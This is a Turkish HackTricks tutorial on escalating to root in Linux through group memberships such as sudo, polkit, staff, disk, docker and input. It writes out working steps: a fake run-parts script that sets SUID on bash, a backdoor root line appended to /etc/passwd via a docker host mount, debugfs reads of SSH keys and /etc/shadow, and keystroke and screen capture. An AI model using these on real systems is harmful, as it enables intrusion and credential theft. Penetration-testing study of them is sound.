# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>İlginç Gruplar - Linux Ayrıcalık Yükseltme

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo/Yönetici Grupları

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Yöntem 1**

**Bazen**, sistemin **/etc/sudoers** ilkesi (veya bu dosyanın içerdiği bir dosya) şu tür girdiler içerir:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Bu, girdilerden herhangi biriyle eşleşen her kullanıcının, `sudo` aracılığıyla herhangi bir hedef kullanıcı olarak herhangi bir komutu çalıştırabileceği anlamına gelir (ilkenin geri kalan hükümlerine tabidir).<sup>[[3]](#references)</sup>

Durum buysa, **root olmak için şu komutu çalıştırmanız yeterlidir**:

```
sudo su
```

`sudo -l` yalnızca bir kullanıcı adı alan kısıtlı bir `adduser` çağrısına izin veriyorsa, henüz mevcut olmayan ve kullanıcıyla aynı adı taşıyan birincil grup oluşturup oluşturmadığını kontrol edin. Bu gruptaki yeni bir hesap, etkin sudoers ilkesi `%group` için zaten ayrıcalık tanıyorsa ayrıcalık kazanabilir; bunu bir ayrıcalık yükseltme yolu olarak görmeden önce hem grup oluşturma davranışını hem de grup kuralını doğrulayın. Hesap oluşturmak sistemi değiştirir; bu nedenle önce ilkeyi inceleyin.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Yöntem 2

Tüm SUID ikililerini bulun ve **Pkexec** ikilisinin olup olmadığını kontrol edin:

```bash
find / -perm -4000 2>/dev/null
```

**pkexec bir SUID ikilisiyse**, istenen eyleme polkit izin verdiğinde başka bir kullanıcı olarak program çalıştırabilir; yalnızca SUID biti root erişimini garanti etmez. **sudo** veya **admin** grubunda olmanın yeterli olduğunu varsaymak yerine, kurulu ilkeyi ve hedef oturumun yetkilendirmesini kontrol edin.<sup>[[4]](#references)[[5]](#references)</sup>

Ayrı bir [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) yolu için öncelikle `pkexec`'in çalıştırılabilir, **root sahibi olan bir SUID** dosyası olduğunu doğrulayın. Bu bite sahip olmayan kurulu bir ikili, güvenlik duyurusunda açıklanan yerel SUID ayrıcalık yükseltme açığı değildir. Üst sürüm dizesi yalnızca ipucu niteliğindedir: dağıtımlar [düzeltmeyi eski paket sürümlerine geri taşıyabilir](https://ubuntu.com/security/CVE-2021-4034); dolayısıyla açığı bulunduğunu söylemeden önce kurulu üretici paketini ve azaltma önlemlerini kontrol edin.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) farklı bir polkit yoludur: `pkexec` SUID açığı değil, D-Bus yetkilendirme yarış durumudur. Kurulu üretici polkit paketini ve erişilebilir, ayrıcalıklı bir D-Bus eyleminin işe yarar bir değişiklik yapıp yapamayacağını inceleyin; hesap oluşturma yolu için AccountsService gibi uygun bir hizmet de gerekir ve yeni grubun sudo erişimi etkin sudo ilkesine bağlıdır. Bildirilen bir polkit sürümü veya kurulu bir hizmet tek başına yalnızca olası bir adaya işaret eder; özellikle üreticilerin [düzeltmeleri eski sürümlere taşıdığı](https://access.redhat.com/security/cve/cve-2021-3560) durumlarda. Pasif numaralandırma yarış durumunu tetiklememelidir.

Hâlâ eski Local Authority arka ucunu kullanan dağıtımlarda, grup kurallarını şu komutla inceleyin:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

İlgili grup adları ve varsayılanlar dağıtıma göre değişir; bir grup burada yalnızca yerel ilke onu belirtiyorsa işe yarar.<sup>[[5]](#references)</sup>

**Root olmak için** şunu çalıştırabilirsiniz:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

**pkexec** 'i çalıştırmayı denediğinizde şu **hatayı** alırsanız:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Kayıtlı bir kimlik doğrulama aracısı bulunmayan bir SSH oturumunda, ilke eyleme izin verecek olsa bile `pkexec` bu hatayla başarısız olabilir; polkit, masaüstü olmayan oturumlar için metin tabanlı bir kimlik doğrulama aracısı olarak `pkttyagent`'i belgeler. Kesin davranış sürüme ve dağıtıma bağlıdır; bu nedenle yerel politikayı ve aracı kurulumunu doğrulayın. Etkilenen NixOS sürümleri için bildirilen bir geçici çözüm, **2 farklı SSH oturumu** kullanır.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Bir hesabın `su` erişimini engelleyen ACL, söz konusu çalıştırılabilir dosyanın erişimini düzenler; yönetici tarafından yetkilendirilen bir eyleme giden tüm yolları değil. Bir yönetici kimlik bilgisi bağımsız olarak açığa çıktıysa, `systemd-run` aracılığıyla geçici bir sistem hizmeti başlatmak gibi ayrı bir eyleme etkin polkit politikasının izin verip vermediğini inceleyin, kimlik doğrulama aracısının hangi kimliği kabul ettiğini ve ortaya çıkan hizmetin hangi kimliği kullanacağını da gözden geçirin. [Polkit, oturum sahibi olarak kimlik doğrulama ile yönetici olarak kimlik doğrulamayı birbirinden ayırır](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), öte yandan [systemd-run sistem yöneticisinden geçici bir hizmet talep edebilir](https://systemd.io/CONTROL_GROUP_INTERFACE/). Bir geçmiş kaydı, yüklü bir komut veya okunabilir bir politika dosyası tek başına yetkilendirme ya da kimlik bilgilerinin geçerliliğini kanıtlamaz; pasif inceleme sırasında kimlik bilgilerini göndermeyin veya bir birim başlatmayın.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheel Grubu

Bazen sudoers politikası şu girdiyi de içerebilir:

```
%wheel	ALL=(ALL:ALL) ALL
```

Bu, girdinin eşleştiği herhangi bir kullanıcının `sudo` aracılığıyla herhangi bir komutu herhangi bir hedef kullanıcı olarak çalıştırabileceği anlamına gelir (politikanın geri kalan hükümlerine tabidir).<sup>[[3]](#references)</sup>

Durum buysa, **root olmak için şu komutu çalıştırmanız yeterlidir**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadow Grubu

İzinlerin bunu mümkün kıldığı sistemlerde **shadow** grubundaki kullanıcılar **/etc/shadow** dosyasını **okuyabilir**; hedefteki gerçek dosya modunu ve ACL'leri doğrulayın:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Bu nedenle dosyayı okuyun ve **bazı özet değerlerin parolasını kırmayı** deneyin.

Özet değerleri incelerken kilit durumuyla ilgili kısa bir not:
- `!` veya `*` içeren girdiler, genellikle parolayla etkileşimli oturum açmaya izin vermez.
- `!hash`, parolanın kilitlendiği anlamına gelir; kalan karakterler, kilitlenmeden önce parola alanında bulunan değeri temsil eder.
- `*` içeren bir alan geçerli bir `crypt(3)` özeti değildir ve UNIX parolasıyla oturum açmayı engeller; bundan hareketle daha önce bir parola belirlenip belirlenmediği sonucuna varmayın.
Doğrudan oturum açma engellense bile bu bilgi, hesapları sınıflandırmak için yararlıdır.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staff Grubu

**staff**: Kullanıcıların root ayrıcalıkları olmadan sistemde yerel değişiklikler yapmasına (`/usr/local`) olanak tanır (her kullanıcının PATH değişkeninde `/usr/local/bin` dizinindeki çalıştırılabilir dosyalar bulunur ve bu dosyalar aynı adlı `/bin` ve `/usr/bin` dosyalarının "yerine geçebilir"). Güvenlik izlemesiyle daha çok ilişkili olan "adm" grubuyla karşılaştırın.<sup>[[2]](#references)[[7]](#references)</sup>

`PATH` içinde `/usr/local/bin` dizininin `/usr/bin` dizininden önce geldiği Debian yapılandırmalarında (aşağıdaki örneklerde olduğu gibi), tam yolu belirtilmeyen bir komut önce `/usr/local/bin` konumundaki kopyaya çözülür; hedefteki etkin `PATH` değerini doğrulayın.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Ayrıcalıklı bir süreç, tam yolu belirtilmeyen bir komutu yazılabilir bir `/usr/local/bin` dizininde arıyorsa, bu komutu değiştirmek işlemin ayrıcalıklarıyla kod çalıştırılmasına yol açabilir; test etmeden önce gerçek yolu ve tetikleyiciyi doğrulayın.

Ubuntu sistemlerinde `pam_motd`, oturum açılırken `run-parts --lsbsysinit` aracılığıyla çalıştırılabilir betikleri root olarak çalıştırır; cron işleri de `run-parts` kullanabilir, ancak bu durum dağıtıma ve yapılandırmaya bağlıdır.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Yeni bir SSH oturum açılışında `pspy`, bu yolun hedefte gerçekten çağrılıp çağrılmadığını doğrulamaya yardımcı olabilir; root yetkisi olmadan süreçlerin komut satırlarını gözlemleyebilir.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Sömür**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Disk Grubu

**disk** grubuna üyelik, blok aygıtlarına ham erişim sağlayabilir ve çoğu zaman **root erişimine yakındır**; Debian bunu büyük ölçüde root yetkisine eşdeğer olarak tanımlar, ancak hedefteki gerçek aygıt izinlerini ve depolama düzenini doğrulayın.<sup>[[7]](#references)</sup>

Yaygın aygıt yolları arasında `/dev/sd*` bulunur; ancak NVMe ve diğer depolama düzenlerinde farklı adlar kullanılır.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs`, ext2/ext3/ext4 dosya sistemlerinde çalışır; yukarıdaki `/root` ve `/etc/shadow` gibi yollar, açılan dosya sisteminin içindeki dosyalardır; `dump` komutunun ikinci argümanı ise yerel dosya sistemindeki bir çıktı yoludur.<sup>[[8]](#references)</sup> Örneğin, bu komut, açılan dosya sistemindeki `/tmp/asd1.txt` dosyasını yerel dosya sistemindeki `/tmp/asd2.txt` yoluna çıkarır:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

`-w` seçeneği dosya sistemini okuma-yazma modunda açar; `write` komutu ise yerel bir dosyayı açılan dosya sistemine kopyalar. Doğrudan yapılan değişiklikler dosya sistemini bozabileceğinden, bu seçeneği bağlı ve kullanımda olan bir dosya sisteminde kullanmaktan kaçının; mümkünse çevrimdışı bir imaj üzerinde çalışın.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Video Grubu

`w` komutunu kullanarak **sistemde kimin oturum açmış olduğunu** bulabilir ve aşağıdakine benzer bir çıktı görebilirsiniz.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

**tty1** girdisi, ilk Linux sanal konsolunu belirtir; özellikle kapsayıcılarda veya diğer ortamlarda, tek başına makinenin başında fiziksel olarak bir kullanıcı bulunduğunu kanıtlamaz.<sup>[[21]](#references)</sup>

Okunabilir bir framebuffer aygıtı sunan sistemlerde **video** grubuna üyelik, bu aygıta erişim sağlayabilir. Linux framebuffer arayüzü, ekran görüntüsü almak için kopyalanabilen, okunabilir bir bellek aygıtı olarak `/dev/fb0` yolunu belgeler; `/sys/class/graphics/fb0/virtual_size` yolu yalnızca ilgili fbdev sysfs özniteliğinin bulunduğu sistemlerde kullanılabilir, bu nedenle önce hedefi kontrol edin.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Yüklü **GIMP** sürümünde ham veri içe aktarıcısı varsa, **`screen.raw`** dosyasını bu içe aktarıcıyla açın; desteklenen özellikler ve denetimler sürüme ve eklentiye göre değişir.<sup>[[22]](#references)</sup>

![Disk Grubu - Video Grubu: Ham görüntüyü açmak için GIMP'i kullanabilir, screen.raw dosyasını seçip dosya türü olarak Raw image data'yı seçebilirsiniz](<../../../images/image (463).png>)

Görüntü Genişliği ve Yüksekliğini framebuffer geometrisiyle eşleşecek şekilde ayarlayın; çıktı okunabilir olana kadar kullanılabilir piksel biçimlerini/Görüntü Türlerini deneyin.<sup>[[9]](#references)</sup>

![Disk Grubu - Video Grubu: Ardından Genişlik ve Yüksekliği ekranda kullanılan değerlere göre değiştirin ve farklı Görüntü Türlerini deneyin (ekranı en iyi göstereni seçin)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Girdi Grubu

`input` grubuna klavye olay aygıtlarını okuma izni verilen sistemlerde, bir üye bu aygıttan gelen ham tuş vuruşlarını gözlemleyebilir. Önce gerçek modu ve ACL'yi kontrol edin: etkin bir yerel oturum bunun yerine `uaccess` ACL'si üzerinden erişim alabilir; yalnızca grup adı erişimi garanti etmez.<sup>[[23]](#references)[[24]](#references)</sup>

Klavyenin `eventX` işleyicisini bulun, mevcut hesabın aygıt düğümünü okuyabildiğini doğrulayın ve ardından `evtest` ile kısa, yetkilendirilmiş bir test izleyin. **`--grab`** kullanmayın: bu seçenek aygıta özel erişim alır ve diğer uygulamaların girdi almasını engelleyebilir.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY`, tamamlanmış metin yerine tuş kodlarını bildirir: `1` basma, `0` bırakma ve `2` tekrarlama anlamına gelir. Bu, fiziksel klavyeyi kullanan başka bir oturumda yazılan tuşları (kimlik bilgileri dahil) açığa çıkarabilir; ancak tek başına root erişimi sağlamaz. Bir masaüstü birleştiricisi, ham aygıt düğümüne erişimi ortadan kaldırmaz.<sup>[[25]](#references)</sup>

Daha kapsamlı kimlik ve oturum denetimleri için [kullanıcılar ve oturumlar](../user-and-session-triage.md) bölümüne bakın.

## <span class="translation-source-anchor" id="root-group"></span>Root Grubu

**root** grubuna üyelik root'un UID'sini sağlamaz, ancak `root` tarafından sahip olunan ve grup tarafından yazılabilir dosyalar, ayrıcalıklı hizmetler veya kitaplıklar bunları kullandığında yine de önemli olabilir. Bir dosyayı ayrıcalık yükseltme yolu olarak değerlendirmeden önce gerçek izinlerini ve nasıl kullanıldığını doğrulayın.

**root üyelerinin hangi dosyaları değiştirebildiğini kontrol edin**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Docker Grubu

`docker` grubuna üyelik, standart rootful kurulumlarda Docker arka plan hizmetine root düzeyinde erişim sağlar. Bağlama noktaları varsayılan olarak hem okuma hem yazma iznine sahip olduğundan, bu arka plan hizmetini denetleyebilen bir kullanıcı ana makinenin `/` dizinini bir kapsayıcıya bağlayıp ana makinedeki dosyaları değiştirebilir; bu, ana makinede fiilen root yetkisi sağlar.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Grup üyeliği `/etc/group`, `/etc/gshadow` ve geçerli süreç belirteci arasında tutarsız olabilir. Bir kullanıcı `id -nG` çıktısında görünmüyor ancak `newgrp docker` başarılı oluyorsa, yeni kabukta `id` komutunun gösterdiği grubu kontrol edin ve Docker yuvasına gerçekten yazılabildiğini, ayrıca yuvanın rootful bir arka plan hizmeti sunduğunu sınayın. Tek başına grup adı, ana makine üzerinde denetim yetkisini kanıtlamaz. Otomatik `newgrp` yoklamasını, parola isteminin envanter çıkarmayı durdurmasını önleyecek şekilde sınırlayın.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Son olarak, yukarıdaki önerilerden hiçbirini beğenmediyseniz veya herhangi bir nedenle işe yaramıyorlarsa (Docker API güvenlik duvarı mı?), burada açıklandığı gibi **ayrıcalıklı bir kapsayıcı çalıştırıp içinden kaçmayı** deneyebilirsiniz:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Docker soketi üzerinde yazma izniniz varsa, [**docker soketini kötüye kullanarak ayrıcalıkların nasıl yükseltileceğiyle ilgili bu yazıyı**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket) okuyun.

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxd Grubu

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Adm Grubu

Genellikle **`adm`** grubunun **üyeleri** , _/var/log/_ içinde bulunan günlük dosyalarını **okuma** iznine sahiptir.\
Bu nedenle, bu gruptaki bir kullanıcıyı ele geçirdiyseniz, kesinlikle **günlüklere göz atmalısınız**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Backup / Operator / lp / Mail Grupları

Bu grupların anlamları, hizmete ve dağıtıma göre değişir. Debian, `backup` grubunu yetki devredilmiş yedekleme/geri yükleme, `lp` grubunu yazıcı arka plan hizmetleri ve `mail` grubunu `/var/mail` için tanımlar; bu nedenle üyeliği bir ayrıcalık yolu olarak değerlendirmeden önce yerel izinleri kontrol edin.<sup>[[7]](#references)</sup>

Bunlar çoğu zaman doğrudan root yetkisi sağlayan yollar değil, **kimlik bilgilerini keşfetme** yollarıdır:
- **backup**: yapılandırma dosyaları, anahtarlar, veritabanı dökümleri veya belirteçler içeren arşivleri açığa çıkarabilir.
- **operator**: hassas çalışma zamanı verilerini sızdırabilecek, platforma özgü operasyonel erişim sağlar.
- **lp**: yazdırma kuyrukları/bekletme dizinleri belge içeriklerini barındırabilir.
- **mail**: e-posta bekletme dizinleri parola sıfırlama bağlantılarını, tek kullanımlık parolaları ve dahili kimlik bilgilerini açığa çıkarabilir.

Üyeliği burada yüksek değerli bir veri ifşası bulgusu olarak değerlendirin ve parola belirteci yeniden kullanımını araştırın.

## <span class="translation-source-anchor" id="auth-group"></span>Auth grubu

OpenBSD'de S/Key yapılandırıldığında `/etc/skey`, `root:auth` tarafından sahiplenilir ve kayıtlara erişim için `auth` grubu gerekir; YubiKey kayıtları `/var/db/yubikey` konumunda saklanır.<sup>[[16]](#references)[[17]](#references)</sup> S/Key veya YubiKey'in etkin olduğu güvenlik açığı bulunan bir OpenBSD 6.6 yapılandırması, `auth` ayrıcalıklarına sahip yerel kullanıcıların root olmasına olanak tanıyordu; Qualys ön koşulu ve istismar zincirini belgeliyor; bağlantısı verilen PoC de bunu uyguluyor.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [GUI oturumu olmadan pkexec/pkttyagent kimlik doğrulaması (NixOS sorunu #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [Sistem Grupları - Debian Wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian Man sayfaları](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — polkit Başvuru Kılavuzu](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — polkit Başvuru Kılavuzu](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian'ı Güvenli Hale Getirme Kılavuzu](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Linux kılavuz sayfası](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Kare Arabelleği Aygıtı — Linux Çekirdeği belgeleri](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu Man sayfaları](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian Man sayfaları](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — ayrıcalıksız Linux süreçlerini izleme](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Docker'ı root olmayan kullanıcı olarak yönetme](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Container'ları çalıştırma — Docker Belgeleri](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD kılavuz sayfaları](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD kılavuz sayfaları](https://man.openbsd.org/login_yubikey.8)
- [18] [OpenBSD'deki kimlik doğrulama güvenlik açıkları — Qualys Güvenlik Danışma Belgesi](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — yerel istismar PoC'si](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux’te ayrılmış aygıtlar (4.x+ sürümü)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Görsel içe ve dışa aktarma — GIMP belgeleri](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [beep aygıtı izinleri kılavuzu — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd kılavuzu](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Girdi olay kodları — Linux çekirdeği belgeleri](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian Manpages](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
